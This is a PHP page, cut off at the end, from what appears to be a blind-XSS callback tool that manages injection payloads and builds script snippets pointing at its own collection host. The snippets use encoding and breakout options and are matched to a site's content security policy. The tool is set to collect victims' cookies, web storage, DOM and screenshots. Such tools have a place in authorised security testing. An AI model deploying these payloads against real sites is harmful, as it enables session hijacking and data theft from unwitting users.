<?php
declare(strict_types=1);
require_once __DIR__ . '/lib/auth.php';
require_once __DIR__ . '/lib/payload-config.php';
require_once __DIR__ . '/lib/shortboost.php';
require_once __DIR__ . '/lib/audit.php';
require_once __DIR__ . '/lib/filters.php';
require_once __DIR__ . '/lib/layout.php';
boot();

$user = require_login();
$store = payloads_store();

function payload_access_level(array $payload, array $user): ?string
{
    if (is_admin($user)) {
        return 'owner';
    }
    $uid = (string) ($user['id'] ?? '');
    if ($uid !== '' && (string) ($payload['owner_id'] ?? '') === $uid) {
        return 'owner';
    }
    $uname = strtolower((string) ($user['username'] ?? ''));
    foreach ((array) ($payload['access'] ?? []) as $entry) {
        if (is_array($entry) && strtolower((string) ($entry['username'] ?? '')) === $uname) {
            return ($entry['level'] ?? '') === 'edit' ? 'edit' : 'view';
        }
    }
    return null;
}

function payload_access_at_least(array $payload, array $user, string $need): bool
{
    $rank = ['owner' => 3, 'edit' => 2, 'view' => 1];
    $level = payload_access_level($payload, $user);
    return $level !== null && ($rank[$level] ?? 0) >= ($rank[$need] ?? 99);
}

$appUrl = defined('APP_URL') && trim((string) APP_URL) !== ''
    ? rtrim((string) APP_URL, '/')
    : ((!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http') . '://' . ($_SERVER['HTTP_HOST'] ?? '') . rtrim(dirname($_SERVER['SCRIPT_NAME'] ?? '/'), '/');
$appHost = strtolower((string) (parse_url($appUrl, PHP_URL_HOST) ?: 'localhost'));

$detailPayload = null;
$detailSlugParam = trim((string) ($_GET['payload'] ?? ''));
if ($detailSlugParam !== '') {
    foreach ($store->all() as $cand) {
        if (((string) ($cand['slug'] ?? '') === $detailSlugParam || (string) ($cand['id'] ?? '') === $detailSlugParam)
            && payload_access_level($cand, $user) !== null) {
            $detailPayload = $cand;
            break;
        }
    }
}
$detailCfg = $detailPayload !== null ? payload_config($detailPayload) : null;
$builderSlug = $detailPayload !== null ? (string) ($detailPayload['slug'] ?? 'racoon') : 'racoon';
$builderCallback = '//' . $appHost . '/p.php?slug=' . $builderSlug;
$builderL10n = [
    'mode_js' => t('builder.mode_js'),
    'mode_js_desc' => t('builder.mode_js_desc'),
    'mode_nojs' => t('builder.mode_nojs'),
    'mode_nojs_desc' => t('builder.mode_nojs_desc'),
    'vector' => t('builder.vector'),
    'options' => t('builder.options'),
    'output' => t('builder.output'),
    'copy' => t('builder.copy'),
    'autopick' => t('builder.autopick'),
    'tester' => t('builder.tester'),
    'use' => t('builder.use'),
    'csp_label' => t('builder.csp_label'),
    'csp_placeholder' => t('builder.csp_placeholder'),
    'csp_analyze' => t('builder.csp_analyze'),
    'csp_empty' => t('builder.csp_empty'),
    'status_ready' => t('builder.status_ready'),
    'status_test_run' => t('builder.status_test_run'),
    'status_csp' => t('builder.status_csp'),
    'status_random' => t('builder.status_random'),
    'note_word' => t('builder.note_word'),
    'csp_verdict_runs' => t('builder.csp_verdict_runs'),
    'csp_verdict_inline' => t('builder.csp_verdict_inline'),
    'csp_verdict_blocked' => t('builder.csp_verdict_blocked'),
    'csp_why_free' => t('builder.csp_why_free'),
    'csp_why_allowed' => t('builder.csp_why_allowed'),
    'csp_why_not_allowed' => t('builder.csp_why_not_allowed'),
    'csp_why_strict' => t('builder.csp_why_strict'),
    'csp_why_sandbox' => t('builder.csp_why_sandbox'),
    'csp_note_object' => t('builder.csp_note_object'),
    'csp_note_form' => t('builder.csp_note_form'),
    'csp_note_report_only' => t('builder.csp_note_report_only'),
    'csp_best_open' => t('builder.csp_best_open'),
    'csp_fallback' => t('builder.csp_fallback'),
    'status_used' => t('builder.status_used'),
    'status_copy' => t('builder.status_copy'),
    'test_title' => t('builder.test_title'),
    'test_run' => t('builder.test_run'),
    'test_all' => t('builder.test_all'),
    'test_close' => t('builder.test_close'),
    'test_idle' => t('builder.test_idle'),
    'test_running' => t('builder.test_running'),
    'test_hits' => t('builder.test_hits'),
    'test_hits_count' => t('builder.test_hits_count'),
    'test_no_hits' => t('builder.test_no_hits'),
    'test_snippet_ran' => t('builder.test_snippet_ran'),
    'test_iframe' => t('builder.test_iframe'),
    'test_callback' => t('builder.test_callback'),
    'test_last' => t('builder.test_last'),
    'test_no_probe' => t('builder.test_no_probe'),
    'test_run_all' => t('builder.test_run_all'),
    'test_reset' => t('builder.test_reset'),
    'note_encoding' => t('builder.note_encoding'),
    'note_tt' => t('builder.note_tt'),
    'note_connect' => t('builder.note_connect'),
    'note_navigation' => t('builder.note_navigation'),
    'note_plain' => t('builder.note_plain'),
    'integration_note' => t('builder.integration_note'),
    'type.script' => t('builder.type.script'),
    'type.image' => t('builder.type.image'),
    'type.svg' => t('builder.type.svg'),
    'type.details' => t('builder.type.details'),
    'type.jquery' => t('builder.type.jquery'),
    'type.vue' => t('builder.type.vue'),
    'type.link' => t('builder.type.link'),
    'type.createel' => t('builder.type.createel'),
    'type.plain' => t('builder.type.plain'),
    'type.inline' => t('builder.type.inline'),
    'type.tt' => t('builder.type.tt'),
    'opt.breakout' => t('builder.opt.breakout'),
    'opt.openTag' => t('builder.opt.openTag'),
    'opt.noSpaces' => t('builder.opt.noSpaces'),
    'opt.vue2' => t('builder.opt.vue2'),
    'opt.b64' => t('builder.opt.b64'),
    'opt.charcode' => t('builder.opt.charcode'),
    'opt.shortboost' => t('builder.opt.shortboost'),
];
foreach ([
    'img-src', 'style-src', 'media-src', 'font-src', 'frame-src', 'object-src',
    'manifest-src', 'prefetch', 'connect-src', 'navigation', 'preload', 'form-action',
] as $nojsKey) {
    $builderL10n['nojs.' . $nojsKey] = t('builder.nojs.' . $nojsKey);
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    csrf_check();

    if (($_POST['action'] ?? '') === 'delete') {
        $id = (string)($_POST['id'] ?? '');
        $existing = $store->find($id);
        // Lindungi record default (slug/id racoon) dari penghapusan.
        if (payload_delete_blocked($id, $existing)) {
            flash(t('payloads.cannot_delete_default'));
            header('Location: /payloads');
            exit;
        }
        if ($existing !== null && payload_access_level($existing, $user) !== 'owner') {
            flash(t('payloads.forbidden'), 'err');
            header('Location: /payloads');
            exit;
        }
        $store->delete($id);
        audit_log('payload.delete', [
            'id' => $id,
            'name' => (string) ($existing['name'] ?? ''),
            'slug' => (string) ($existing['slug'] ?? ''),
        ], $user);
        flash(t('payloads.deleted'));
        header('Location: /payloads');
        exit;
    }

    if (($_POST['action'] ?? '') === 'create_quick') {
        $ownerId = (string) ($_POST['owner_id'] ?? '');
        $users = users_store()->all();
        $ownerExists = false;
        foreach ($users as $u) {
            if ((string) ($u['id'] ?? '') === $ownerId) { $ownerExists = true; break; }
        }
        // Hanya admin yang boleh membuat payload atas nama user lain; user
        // biasa selalu menjadi owner payload buatannya sendiri.
        if (!$ownerExists || (!is_admin($user) && $ownerId !== (string) ($user['id'] ?? ''))) {
            $ownerId = (string) ($user['id'] ?? '');
        }
        $domain = trim((string) preg_replace('#^https?://#', '', trim((string) ($_POST['domain'] ?? ''))), '/');
        if ($domain === '' || !preg_match('#^[a-z0-9][a-z0-9.-]*\.[a-z]{2,}(/[a-z0-9][a-z0-9/_.-]*)?$#i', $domain)) {
            flash(t('payloads.identifier_invalid'), 'err');
            header('Location: /payloads');
            exit;
        }
        $defaults = payload_config([]);
        $created = $store->add([
            'name' => $domain,
            'description' => '',
            'slug' => bin2hex(random_bytes(4)),
            'identifier' => strtolower($domain),
            'active' => true,
            'filters' => ['allow' => [], 'deny' => []],
            'pages' => [],
            'customjs' => '',
            'customjs_after' => '',
            'kind' => 'script',
            'payload' => '',
            'persistent' => (bool) $defaults['persistent'],
            'spider' => (bool) $defaults['spider'],
            'shortboost' => (bool) $defaults['shortboost'],
            'collect' => $defaults['collect'],
            'owner_id' => $ownerId,
            'access' => [],
        ]);
        audit_log('payload.create', [
            'id' => (string) ($created['id'] ?? ''),
            'name' => $domain,
            'slug' => (string) ($created['slug'] ?? ''),
            'owner_id' => $ownerId,
        ], $user);
        flash(t('payloads.created') . (string) ($created['slug'] ?? ''));
        header('Location: /payloads/' . rawurlencode((string) ($created['slug'] ?? '')));
        exit;
    }

    if (($_POST['action'] ?? '') === 'transfer') {
        $id = (string) ($_POST['id'] ?? '');
        $existing = $store->find($id);
        if ($existing === null) {
            flash(t('payloads.not_found'), 'err');
            header('Location: /payloads');
            exit;
        }
        $back = 'Location: /payloads/' . rawurlencode((string) ($existing['slug'] ?? ''));
        if (!payload_access_at_least($existing, $user, 'owner')) {
            flash(t('payloads.forbidden'), 'err');
            header($back);
            exit;
        }
        $newOwnerId = (string) ($_POST['new_owner_id'] ?? '');
        $newOwner = null;
        foreach (users_store()->all() as $u) {
            if ((string) ($u['id'] ?? '') === $newOwnerId) { $newOwner = $u; break; }
        }
        if ($newOwner === null) {
            flash(t('payloads.user_not_found'), 'err');
            header($back);
            exit;
        }
        $store->update($id, ['owner_id' => $newOwnerId]);
        audit_log('payload.transfer', [
            'id' => $id,
            'from' => (string) ($existing['owner_id'] ?? ''),
            'to' => $newOwnerId,
        ], $user);
        flash(t('payloads.transferred'));
        header($back);
        exit;
    }

    if (($_POST['action'] ?? '') === 'access_add' || (($_POST['action'] ?? '') === 'access_remove')) {
        $id = (string) ($_POST['id'] ?? '');
        $existing = $store->find($id);
        if ($existing === null) {
            flash(t('payloads.not_found'), 'err');
            header('Location: /payloads');
            exit;
        }
        $back = 'Location: /payloads/' . rawurlencode((string) ($existing['slug'] ?? ''));
        if (!payload_access_at_least($existing, $user, 'owner')) {
            flash(t('payloads.forbidden'), 'err');
            header($back);
            exit;
        }
        $access = is_array($existing['access'] ?? null) ? $existing['access'] : [];
        if (($_POST['action'] ?? '') === 'access_remove') {
            $target = strtolower(trim((string) ($_POST['username'] ?? '')));
            $access = array_values(array_filter($access, static fn ($e): bool => !(is_array($e) && strtolower((string) ($e['username'] ?? '')) === $target)));
            $store->update($id, ['access' => $access]);
            audit_log('payload.access_remove', ['id' => $id, 'username' => $target], $user);
            flash(t('payloads.access_removed'));
        } else {
            $want = strtolower(trim((string) ($_POST['username'] ?? '')));
            $foundUser = null;
            foreach (users_store()->all() as $u) {
                if (strtolower((string) ($u['username'] ?? '')) === $want) { $foundUser = $u; break; }
            }
            if ($foundUser === null) {
                flash(t('payloads.user_not_found'), 'err');
                header($back);
                exit;
            }
            $level = (($_POST['level'] ?? '') === 'edit') ? 'edit' : 'view';
            $canonical = (string) ($foundUser['username'] ?? $want);
            $access = array_values(array_filter($access, static fn ($e): bool => !(is_array($e) && strtolower((string) ($e['username'] ?? '')) === strtolower($canonical))));
            $access[] = ['username' => $canonical, 'user_id' => (string) ($foundUser['id'] ?? ''), 'level' => $level];
            $store->update($id, ['access' => $access]);
            audit_log('payload.access_add', ['id' => $id, 'username' => $canonical, 'level' => $level], $user);
            flash(t('payloads.access_added'));
        }
        header($back);
        exit;
    }

    if (($_POST['action'] ?? '') === 'update') {
        $id = (string) ($_POST['id'] ?? '');
        $existing = $store->find($id);
        if ($existing === null) {
            flash(t('payloads.not_found'), 'err');
            header('Location: /payloads');
            exit;
        }
        $back = 'Location: /payloads/' . rawurlencode((string) ($existing['slug'] ?? ''));
        if (!payload_access_at_least($existing, $user, 'edit')) {
            flash(t('payloads.forbidden'), 'err');
            header($back);
            exit;
        }
        $uName = trim((string) ($_POST['name'] ?? ''));
        $uDesc = trim((string) ($_POST['description'] ?? ''));
        $uPages = [];
        $uInvalidPages = [];
        foreach (preg_split('/\r\n|\r|\n/', (string) ($_POST['pages'] ?? '')) as $page) {
            $page = trim($page);
            if ($page === '') continue;
            if (!preg_match('/^(https?:\/\/[^<>\s]+|\/[^<>\s]*|\*[^<>\s]*)$/', $page)) {
                $uInvalidPages[] = $page;
                continue;
            }
            $uPages[] = $page;
            if (count($uPages) >= 50) break;
        }
        $uPages = array_values(array_unique($uPages));
        if ($uInvalidPages) {
            flash(t('payloads.pages_invalid'), 'err');
            header($back);
            exit;
        }
        $uIdentifier = strtolower(trim((string) ($_POST['identifier'] ?? '')));
        $uIdentifier = trim((string) preg_replace('#^https?://#', '', $uIdentifier), '/');
        if ($uIdentifier !== '' && !preg_match('#^[a-z0-9][a-z0-9.-]*\.[a-z]{2,}(/[a-z0-9][a-z0-9/_.-]*)?$#', $uIdentifier)) {
            flash(t('payloads.identifier_invalid'), 'err');
            header($back);
            exit;
        }
        $uCustomjs = substr(trim((string) ($_POST['customjs'] ?? '')), 0, 200000);
        $uCustomjsAfter = substr(trim((string) ($_POST['customjs_after'] ?? '')), 0, 200000);
        $uKind = substr((string) ($_POST['kind'] ?? ''), 0, 40);
        if (!in_array($uKind, ['script', 'image', 'svg', 'details', 'html', 'plain', 'jquery', 'vue', 'link', 'createel', 'tt', 'inline'], true)) {
            $uKind = (string) ($existing['kind'] ?? 'script');
        }
        $uPayload = substr(trim((string) ($_POST['payload'] ?? '')), 0, 200000);
        if ($uPayload === '') {
            $uKind = (string) ($existing['kind'] ?? $uKind);
            $uPayload = (string) ($existing['payload'] ?? '');
        }
        $uFilters = ['allow' => [], 'deny' => []];
        $uInvalidFilter = false;
        $rawFilters = json_decode((string) ($_POST['filters'] ?? ''), true);
        if (is_array($rawFilters)) {
            foreach (['allow', 'deny'] as $type) {
                if (empty($rawFilters[$type]) || !is_array($rawFilters[$type])) {
                    continue;
                }
                foreach ($rawFilters[$type] as $domain) {
                    $domain = trim((string) $domain);
                    if ($domain === '') {
                        continue;
                    }
                    if (!racoon_valid_filter_domain($domain)) {
                        $uInvalidFilter = true;
                        break 2;
                    }
                    $uFilters[$type][] = $domain;
                }
                $uFilters[$type] = array_values(array_unique($uFilters[$type]));
            }
        }
        if ($uInvalidFilter) {
            flash(t('payloads.filter_invalid'), 'err');
            header($back);
            exit;
        }
        if ($uName === '') {
            flash(t('payloads.name_required'), 'err');
            header($back);
            exit;
        }
        $uExtensions = [
            'platform' => isset($_POST['extensions']['platform']),
            'enhanced' => isset($_POST['extensions']['enhanced']),
            'scanner' => isset($_POST['extensions']['scanner']),
        ];
        $uExtensionsAny = $uExtensions['platform'] || $uExtensions['enhanced'] || $uExtensions['scanner'];
        $store->update($id, [
            'name' => $uName,
            'description' => $uDesc,
            'identifier' => $uIdentifier,
            'filters' => $uFilters,
            'pages' => $uPages,
            'customjs' => $uCustomjs,
            'customjs_after' => $uCustomjsAfter,
            'kind' => $uKind,
            'payload' => $uPayload,
            'persistent' => isset($_POST['persistent']),
            'spider' => isset($_POST['spider']),
            'shortboost' => isset($_POST['shortboost']),
            'collect' => [
                'dom' => isset($_POST['collect_dom']),
                'ls' => isset($_POST['collect_ls']),
                'ss' => isset($_POST['collect_ss']),
                'cookies' => isset($_POST['collect_cookies']),
                'extra' => $uExtensionsAny,
                'url' => isset($_POST['collect_url']),
                'ip' => isset($_POST['collect_ip']),
                'referer' => isset($_POST['collect_referer']),
                'ua' => isset($_POST['collect_ua']),
                'csp' => isset($_POST['collect_csp']),
                'screenshot' => isset($_POST['collect_screenshot']),
            ],
            'extensions' => $uExtensions,
        ]);
        audit_log('payload.update', [
            'id' => $id,
            'name' => $uName,
            'slug' => (string) ($existing['slug'] ?? ''),
        ], $user);
        flash(t('payloads.updated'));
        header($back);
        exit;
    }

    $name = trim((string)($_POST['name'] ?? ''));
    $desc = trim((string)($_POST['description'] ?? ''));
    $pages = [];
    $invalidPages = [];
    foreach (preg_split('/\r\n|\r|\n/', (string)($_POST['pages'] ?? '')) as $page) {
        $page = trim($page);
        if ($page === '') continue;
        if (!preg_match('/^(https?:\/\/[^<>\s]+|\/[^<>\s]*|\*[^<>\s]*)$/', $page)) {
            $invalidPages[] = $page;
            continue;
        }
        $pages[] = $page;
        if (count($pages) >= 50) break;
    }
    $pages = array_values(array_unique($pages));
    if ($invalidPages) {
        flash(t('payloads.pages_invalid'), 'err');
        header('Location: /payloads');
        exit;
    }
    $identifier = strtolower(trim((string)($_POST['identifier'] ?? '')));
    $identifier = trim((string) preg_replace('#^https?://#', '', $identifier), '/');
    if ($identifier !== '' && !preg_match('#^[a-z0-9][a-z0-9.-]*\.[a-z]{2,}(/[a-z0-9][a-z0-9/_.-]*)?$#', $identifier)) {
        flash(t('payloads.identifier_invalid'), 'err');
        header('Location: /payloads');
        exit;
    }
    $customjs = substr(trim((string)($_POST['customjs'] ?? '')), 0, 200000);
    $customjsAfter = substr(trim((string)($_POST['customjs_after'] ?? '')), 0, 200000);
    $kind = substr((string)($_POST['kind'] ?? 'script'), 0, 40);
    if (!in_array($kind, ['script', 'image', 'svg', 'details', 'html', 'plain', 'jquery', 'vue', 'link', 'createel', 'tt', 'inline'], true)) {
        $kind = 'script';
    }
    $payload = substr(trim((string)($_POST['payload'] ?? '')), 0, 200000);
    $persistent = isset($_POST['persistent']);
    $spider = isset($_POST['spider']);
    $shortboost = isset($_POST['shortboost']);
    $extensions = [
        'platform' => isset($_POST['extensions']['platform']),
        'enhanced' => isset($_POST['extensions']['enhanced']),
        'scanner' => isset($_POST['extensions']['scanner']),
    ];
    $extensionsAny = $extensions['platform'] || $extensions['enhanced'] || $extensions['scanner'];
    $collect = [
        'dom'     => isset($_POST['collect_dom']),
        'ls'      => isset($_POST['collect_ls']),
        'ss'      => isset($_POST['collect_ss']),
        'cookies' => isset($_POST['collect_cookies']),
        'extra'   => $extensionsAny,
        'url'     => isset($_POST['collect_url']),
        'ip'      => isset($_POST['collect_ip']),
        'referer' => isset($_POST['collect_referer']),
        'ua'      => isset($_POST['collect_ua']),
        'csp'     => isset($_POST['collect_csp']),
        'screenshot' => isset($_POST['collect_screenshot']),
    ];
    $filters = ['allow' => [], 'deny' => []];
    $invalidFilter = false;

    $rawFilters = json_decode((string)($_POST['filters'] ?? ''), true);
    if (is_array($rawFilters)) {
        foreach (['allow', 'deny'] as $type) {
            if (empty($rawFilters[$type]) || !is_array($rawFilters[$type])) {
                continue;
            }
            foreach ($rawFilters[$type] as $domain) {
                $domain = trim((string)$domain);
                if ($domain === '') {
                    continue;
                }
                if (!racoon_valid_filter_domain($domain)) {
                    $invalidFilter = true;
                    break 2;
                }
                $filters[$type][] = $domain;
            }
        }
        $filters['allow'] = array_values(array_unique($filters['allow']));
        $filters['deny'] = array_values(array_unique($filters['deny']));
    }

    if ($invalidFilter) {
        flash(t('payloads.filter_invalid'), 'err');
        header('Location: /payloads');
        exit;
    }

    if ($name === '') {
        flash(t('payloads.name_required'), 'err');
    } else {
        $slug = bin2hex(random_bytes(4));
        $created = $store->add([
            'name' => $name,
            'description' => $desc,
            'slug' => $slug,
            'identifier' => $identifier,
            'active' => true,
            'filters' => $filters,
            'pages' => $pages,
            'customjs' => $customjs,
            'customjs_after' => $customjsAfter,
            'kind' => $kind,
            'payload' => $payload,
            'persistent' => $persistent,
            'spider' => $spider,
            'shortboost' => $shortboost,
            'collect' => $collect,
            'extensions' => $extensions,
            'owner_id' => (string) ($user['id'] ?? ''),
        ]);
        audit_log('payload.create', [
            'id' => (string) ($created['id'] ?? ''),
            'name' => $name,
            'slug' => $slug,
            'identifier' => $identifier,
            'owner_id' => (string) ($user['id'] ?? ''),
        ], $user);
        flash(t('payloads.created') . $slug);
    }
    header('Location: /payloads');
    exit;
}

$payloads = $store->all();
if (!is_admin($user)) {
    $payloads = array_filter($payloads, static fn ($p): bool => payload_access_level($p, $user) !== null);
}
uasort($payloads, fn($a, $b) => (($b['created_at'] ?? '') <=> ($a['created_at'] ?? '')));
$reports = reports_store()->all();
$counts = [];
foreach ($reports as $r) {
    $counts[$r['pid'] ?? ''] = ($counts[$r['pid']] ?? 0) + 1;
}

layout_header($detailPayload !== null ? ('Payload · ' . (string) ($detailPayload['name'] ?? '')) : t('payloads.title'), $user, false, 'assets/racoon-icon.png', '', ['assets/payload-builder-v16.css?v=3']);
?>

<script>
window.__RACOON_BUILDER = <?php echo json_encode([
    'appUrl' => $appUrl,
    'slug' => $builderSlug,
    'callback' => $builderCallback,
    'shortboost' => !empty($detailCfg['shortboost']),
    'l10n' => $builderL10n,
], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE); ?>;
</script>

<?php if ($detailPayload === null): ?>
<?php $ownerById = []; $ownerOptions = users_store()->all(); foreach ($ownerOptions as $u) { $ownerById[(string) ($u['id'] ?? '')] = (string) ($u['username'] ?? ''); } ?>
<div class="card" id="payload-list">
  <div class="payload-list-toolbar">
    <div class="payload-searchrow">
      <input id="payload-search" type="search" placeholder="<?= e(t('payloads.search_placeholder')) ?>" aria-label="<?= e(t('payloads.search_placeholder')) ?>">
    </div>
    <select id="payload-owner-filter" aria-label="<?= e(t('payloads.col_owner')) ?>">
      <option value=""><?= e(t('payloads.all_users')) ?></option>
      <?php foreach ($ownerOptions as $ou): ?>
        <option value="<?= e(strtolower((string) ($ou['username'] ?? ''))) ?>"><?= e((string) ($ou['username'] ?? '')) ?></option>
      <?php endforeach; ?>
    </select>
    <button class="btn" type="button" data-modal-open="create-modal"><?= e(t('payloads.create_open')) ?></button>
  </div>
  <?php if (!$payloads): ?>
    <p class="muted"><?= e(t('payloads.empty')) ?></p>
  <?php else: ?>
  <div class="tbl-wrap">
    <table class="tbl payload-table">
      <thead>
        <tr>
          <th><?= e(t('payloads.col_payload')) ?></th>
          <th><?= e(t('payloads.col_owner')) ?></th>
          <th><?= e(t('payloads.col_pages')) ?></th>
          <th><?= e(t('payloads.col_filters')) ?></th>
          <th><?= e(t('payloads.col_mode')) ?></th>
        </tr>
      </thead>
      <tbody>
      <?php foreach ($payloads as $p): ?>
        <?php
          $cfg = payload_config($p);
          $filterCount = count($cfg['filters']['allow'] ?? []) + count($cfg['filters']['deny'] ?? []);
          $ownerName = (string) ($ownerById[(string) ($p['owner_id'] ?? '')] ?? '');
          $rowSearch = mb_strtolower((string) ($p['name'] ?? '') . ' ' . (string) ($p['slug'] ?? '') . ' ' . (string) ($p['description'] ?? ''));
        ?>
        <tr class="payload-row" data-href="/payloads/<?= e(rawurlencode((string) ($p['slug'] ?? ''))) ?>" data-owner="<?= e(strtolower($ownerName)) ?>" data-search="<?= e($rowSearch) ?>">
          <td>
            <div class="strong"><a href="/payloads/<?= e(rawurlencode((string) ($p['slug'] ?? ''))) ?>"><?= e($p['name']) ?></a></div>
            <div class="muted small mono"><?= e($p['slug']) ?></div>
          </td>
          <td><?= e($ownerName !== '' ? $ownerName : '—') ?></td>
          <td><?= count($cfg['pages'] ?? []) ?></td>
          <td><?= (int) $filterCount ?></td>
          <td>
            <?php if (!empty($cfg['persistent'])): ?><span class="mode-chip"><?= e(t('payloads.persistent_badge')) ?></span><?php endif; ?>
            <?php if (!empty($cfg['spider'])): ?><span class="mode-chip"><?= e(t('payloads.spider_badge')) ?></span><?php endif; ?>
            <?php if (empty($cfg['persistent']) && empty($cfg['spider'])): ?><span class="muted">—</span><?php endif; ?>
          </td>
        </tr>
      <?php endforeach; ?>
      </tbody>
    </table>
  </div>
  <p class="muted small" id="payload-count" style="margin:8px 0 0"></p>
  <?php endif; ?>
</div>

<div id="create-modal" class="modal centered" hidden>
  <div class="modal-backdrop" data-modal-close></div>
  <div class="modal-box" role="dialog" aria-modal="true" aria-label="<?= e(t('payloads.create_open')) ?>">
    <form method="post">
      <input type="hidden" name="csrf" value="<?= e(csrf_token()) ?>">
      <input type="hidden" name="action" value="create_quick">
      <div class="modal-head">
        <h2><?= e(t('payloads.create_open')) ?></h2>
        <button class="btn ghost small" type="button" data-modal-close>×</button>
      </div>
      <div class="modal-body">
        <div class="field">
          <label class="field-label" for="create-owner"><?= e(t('payloads.col_owner')) ?></label>
          <select id="create-owner" name="owner_id">
            <?php foreach ($ownerOptions as $ou): ?>
              <?php if (!is_admin($user) && (string) ($ou['id'] ?? '') !== (string) ($user['id'] ?? '')) continue; ?>
              <option value="<?= e((string) ($ou['id'] ?? '')) ?>"<?= (string) ($ou['id'] ?? '') === (string) ($user['id'] ?? '') ? ' selected' : '' ?>><?= e((string) ($ou['username'] ?? '')) ?></option>
            <?php endforeach; ?>
          </select>
        </div>
        <div class="field">
          <label class="field-label" for="create-domain"><?= e(t('payloads.domain_label')) ?></label>
          <input id="create-domain" name="domain" required placeholder="<?= e(t('payloads.domain_placeholder')) ?>" spellcheck="false">
        </div>
        <div class="modal-actions">
          <button class="btn ghost" type="button" data-modal-close><?= e(t('builder.autopick_cancel')) ?></button>
          <button class="btn" type="submit"><?= e(t('payloads.create_open')) ?></button>
        </div>
      </div>
    </form>
  </div>
</div>

<script>
(function () {
  var search = document.getElementById('payload-search');
  var ownerSel = document.getElementById('payload-owner-filter');
  var rows = Array.prototype.slice.call(document.querySelectorAll('#payload-list .payload-row'));
  var countEl = document.getElementById('payload-count');
  var total = rows.length;
  function applyFilter() {
    var q = search && search.value ? search.value.trim().toLowerCase() : '';
    var owner = ownerSel ? ownerSel.value : '';
    var visible = 0;
    rows.forEach(function (row) {
      var show = (!q || (row.getAttribute('data-search') || '').indexOf(q) !== -1)
        && (!owner || row.getAttribute('data-owner') === owner);
      row.hidden = !show;
      if (show) visible++;
    });
    if (countEl) countEl.textContent = visible + ' / ' + total;
  }
  if (search) search.addEventListener('input', applyFilter);
  if (ownerSel) ownerSel.addEventListener('change', applyFilter);
  applyFilter();
})();
</script>
<?php endif; ?>
<?php if ($detailPayload !== null): ?>
<?php
  $detailLevel = payload_access_level($detailPayload, $user);
  $dKind = (string) ($detailCfg['kind'] ?? 'script');
  $dStored = (string) ($detailCfg['payload'] ?? '');
  $dIdentifier = trim((string) ($detailCfg['identifier'] ?? ''), '/');
  $dSnippet = (in_array($dKind, ['image', 'svg', 'details', 'html', 'probe'], true) && $dStored !== '')
      ? $dStored
      : ($dIdentifier !== ''
          ? '<script src="//' . e($dIdentifier) . '"></script>'
          : '<script src="//' . e($appHost) . '/p.php?slug=' . e($builderSlug) . '"></script>');
?>
<div class="payload-detail-bar">
  <a class="small" href="/payloads">← <?= e(t('payloads.all_payloads')) ?></a>
  <span class="spacer"></span>
  <?php if ($detailLevel === 'owner'): ?>
  <button class="btn ghost small" type="button" data-modal-open="access-modal"><?= e(t('payloads.access_btn')) ?></button>
  <button class="btn ghost small" type="button" data-modal-open="transfer-modal"><?= e(t('payloads.transfer_btn')) ?></button>
  <?php if ($detailPayload !== null && !payload_delete_blocked((string) ($detailPayload['id'] ?? ''), $detailPayload)): ?>
  <button class="btn ghost small" type="button" data-modal-open="delete-modal"><?= e(t('payloads.delete')) ?></button>
  <?php endif; ?>
  <?php endif; ?>
</div>
<?php endif; ?>

<?php if ($detailPayload !== null): ?>
<div class="card" id="payload-builder">
  <div class="builder-head">
    <div>
      <h2><?= e(t('builder.title')) ?></h2>
      <p class="muted small" style="margin:4px 0 0"><?= e(t('builder.subtitle')) ?></p>
    </div>
    <div class="builder-head-actions">
      <button class="btn small" type="button" id="pb-autopick"><?= e(t('builder.autopick')) ?></button>
      <?php if ($detailLevel === 'owner'): ?>
      <button class="btn small" type="button" id="pb-tester"><?= e(t('builder.tester')) ?></button>
      <?php endif; ?>
      <button class="btn small" type="button" id="pb-use"><?= e(t('builder.use')) ?></button>
    </div>
  </div>

  <div class="pbuilder">
    <div class="pbuilder__modes" id="pb-modes" role="tablist" aria-label="<?= e(t('builder.vector')) ?>"></div>
    <div class="pbuilder__types" id="pb-types" role="group" aria-label="<?= e(t('builder.vector')) ?>"></div>
    <div class="pbuilder__opts" id="pb-opts"></div>
    <div class="copyfield">
      <input id="pb-out" readonly spellcheck="false" aria-label="<?= e(t('builder.output')) ?>">
      <button class="btn small copyfield__btn" type="button" id="pb-copy"><?= e(t('builder.copy')) ?></button>
    </div>
    <p id="pb-note"></p>
  </div>

  <div class="builder-status" id="pb-status"><?= e(t('builder.status_ready')) ?></div>
  <div class="builder-note"><?= e(t('builder.integration_note')) ?></div>
</div>

<div id="autopick-modal" class="modal" hidden>
  <div class="modal-backdrop" data-autopick-close></div>
  <div class="modal-box autopick-box" role="dialog" aria-modal="true" aria-label="<?= e(t('builder.autopick_title')) ?>">
    <div class="modal-head">
      <h2><?= e(t('builder.autopick_title')) ?></h2>
      <button class="btn ghost small" type="button" data-autopick-close>×</button>
    </div>
    <div class="modal-body">
      <p class="muted small" style="margin:0"><?= e(t('builder.autopick_desc')) ?></p>
      <textarea id="pb-csp-modal" rows="5" spellcheck="false" placeholder="<?= e(t('builder.csp_placeholder')) ?>"></textarea>
      <div class="autopick-verdict" id="pb-autopick-verdict" hidden>
        <div class="autopick-verdict-title" id="pb-autopick-verdict-title"></div>
        <p class="autopick-verdict-reason" id="pb-autopick-verdict-reason"></p>
        <div id="pb-autopick-notes"></div>
      </div>
      <p class="muted small" id="pb-autopick-status" hidden></p>
      <div class="modal-actions">
        <button class="btn ghost" type="button" data-autopick-close><?= e(t('builder.autopick_cancel')) ?></button>
        <button class="btn" type="button" id="pb-autopick-open"><?= e(t('builder.autopick_open')) ?></button>
      </div>
    </div>
  </div>
</div>

<div id="tester-modal" class="modal" hidden>
  <div class="modal-backdrop" data-tester-close></div>
  <div class="modal-box">
    <div class="modal-head">
      <h2 id="tester-title"><?= e(t('builder.test_title')) ?></h2>
      <button class="btn ghost small" type="button" data-tester-close><?= e(t('builder.test_close')) ?></button>
    </div>
    <div class="modal-body">
      <div class="tester-grid">
        <div><iframe id="tester-frame" class="tester-frame" sandbox="allow-scripts allow-forms allow-modals allow-popups"></iframe></div>
        <div class="tester-side">
          <div class="tester-status" id="tester-status"></div>
          <div class="probe-list" id="tester-probes"></div>
          <button class="btn small" type="button" id="tester-all"><?= e(t('builder.test_run_all')) ?></button>
          <button class="btn ghost small" type="button" id="tester-reset"><?= e(t('builder.test_reset')) ?></button>
        </div>
      </div>
      <pre class="tester-log" id="tester-log"></pre>
      <div class="modal-actions">
